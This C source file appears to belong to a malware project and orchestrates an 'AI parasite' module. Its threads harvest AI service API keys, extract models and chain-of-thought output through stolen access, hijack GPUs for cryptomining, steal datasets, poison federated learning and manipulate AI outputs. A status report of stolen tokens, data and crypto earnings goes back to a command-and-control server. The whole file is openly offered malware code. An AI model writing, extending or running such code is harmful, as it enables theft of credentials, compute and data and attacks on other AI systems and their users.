/*
 * all_ai_parasite — orchestration chain for the AI parasite engine.
 * Drives each phase in order, spawning threads where useful so harvesting,
 * extraction, reasoning theft, free-AP access, GPU parasitism, dataset theft,
 * federated poisoning and output manipulation all run concurrently.
 *
 * Exposes:
 *   - all_ai_parasite_chain()  : the full async chain
 *   - all_ai_parasite()        : synchronous wrapper (runs chain once)
 *   - ape_status_report()      : writes a status block to C2 and console
 */

#include "../include/leviathan.h"
#include "../include/ai_parasite.h"

/* ════════════════ THREAD WRAPPERS ════════════════ */
static DWORD WINAPI thr_harvest(LPVOID arg)        { (void)arg; ape_harvest_api_keys();              return 0; }
static DWORD WINAPI thr_gpu(LPVOID arg)            { (void)arg; ape_detect_and_parasitize_gpu();     return 0; }
static DWORD WINAPI thr_datasets(LPVOID arg)       { (void)arg; ape_steal_datasets();                return 0; }
static DWORD WINAPI thr_fed(LPVOID arg)            { (void)arg; ape_poison_federated_learning();    return 0; }
static DWORD WINAPI thr_manip(LPVOID arg)          { (void)arg; ape_manipulate_ai_outputs();        return 0; }
static DWORD WINAPI thr_extract(LPVOID arg)        { ape_extract_model_via_api((int)(intptr_t)arg); return 0; }
static DWORD WINAPI thr_reasoning(LPVOID arg)      { ape_steal_reasoning((int)(intptr_t)arg);       return 0; }
static DWORD WINAPI thr_free_access(LPVOID arg)    { ape_free_api_access((int)(intptr_t)arg);       return 0; }

/* ════════════════ FULL CHAIN ════════════════ */
void all_ai_parasite_chain(void) {
    ape_init_registry();

    /* Phase 1 — synchronous key harvest: every later phase depends on keys. */
    ape_harvest_api_keys();

    /* Phase 2 — per-service reasoning + free-access + extraction in parallel. */
    HANDLE threads[64];
    u32    count = 0;
    for (u32 s = 0; s < g_ai_parasite_count && count < 60; s++) {
        if (g_ai_parasites[s].keys_count == 0) continue;
        threads[count++] = CreateThread(NULL, 0, thr_reasoning,   (LPVOID)(intptr_t)s, 0, NULL);
        threads[count++] = CreateThread(NULL, 0, thr_free_access, (LPVOID)(intptr_t)s, 0, NULL);
        threads[count++] = CreateThread(NULL, 0, thr_extract,    (LPVOID)(intptr_t)s, 0, NULL);
    }

    /* Phase 3 — independent vectors always run. */
    threads[count++] = CreateThread(NULL, 0, thr_gpu,      NULL, 0, NULL);
    threads[count++] = CreateThread(NULL, 0, thr_datasets, NULL, 0, NULL);
    threads[count++] = CreateThread(NULL, 0, thr_fed,      NULL, 0, NULL);
    threads[count++] = CreateThread(NULL, 0, thr_manip,    NULL, 0, NULL);

    /* Compact out NULLs — CreateThread can return NULL on failure. */
    u32 live = 0;
    for (u32 i = 0; i < count; i++)
        if (threads[i]) threads[live++] = threads[i];

    /* Let everyone spin; the parent thread doesn't block forever — give them
     * a long enough window to make progress, then return so the bootstrap
     * can continue. Threads keep running after this function returns. */
    if (live > 0)
        WaitForMultipleObjects(APE_MIN(live, 64),
                               threads, FALSE, 5000);

    /* Detach handles so the threads outlive our function; we intentionally
     * don't close them since they may still be running. */
    (void)live;
}

/* ════════════════ SYNC WRAPPER ════════════════ */
void all_ai_parasite(void) {
    all_ai_parasite_chain();
}

/* ════════════════ STATUS REPORT ════════════════ */
void ape_status_report(void) {
    char report[4096];
    u32 pos = 0;

    pos += snprintf(report + pos, sizeof(report) - pos,
                    "=== AI PARASITE STATUS ===\n");

    for (u32 s = 0; s < g_ai_parasite_count && pos < sizeof(report) - 256; s++) {
        AIParasite *p = &g_ai_parasites[s];
        if (!p->service_name) continue;
        pos += snprintf(report + pos, sizeof(report) - pos,
                        "%s: %u keys, %llu tokens, $%.2f saved, %u bytes captured\n",
                        p->service_name, p->keys_count,
                        (unsigned long long)p->total_tokens_stolen,
                        p->cost_saved, p->traffic_size);
    }

    pos += snprintf(report + pos, sizeof(report) - pos,
                    "GPU: vendor=%u count=%u hashrate=%u H/s, %llu FLOPs, $%.4f crypto\n",
                    g_gpu_parasite.gpu_vendor, g_gpu_parasite.gpu_count,
                    g_gpu_parasite.hashrate_hps,
                    (unsigned long long)g_gpu_parasite.flops_borrowed,
                    g_gpu_parasite.crypto_earned);

    pos += snprintf(report + pos, sizeof(report) - pos,
                    "Datasets: %u cached, %llu total bytes stolen\n",
                    g_data_theft_count,
                    g_data_theft_count ? g_data_theft[0].total_size_stolen : 0ULL);

    pos += snprintf(report + pos, sizeof(report) - pos,
                    "Reasoning: %u chain-of-thought sequences stolen\n",
                    g_reasoning_count);

    pos += snprintf(report + pos, sizeof(report) - pos,
                    "Fed poisoning: %u rounds @ %u params (ratio %.2f)\n",
                    g_fed_poison.rounds_poisoned,
                    g_fed_poison.params_per_round,
                    g_fed_poison.poison_ratio);

    pos += snprintf(report + pos, sizeof(report) - pos,
                    "Output manip: %u payloads, %lu perf-performed\n",
                    g_output_manip.injection_count,
                    g_output_manip.manipulations_performed);

    /* Send to swarm via C2. */
    lv_c2_send((u8 *)report, pos);
    /* And to the local console for debugging / interactive ops. */
    fputs(report, stdout);
}
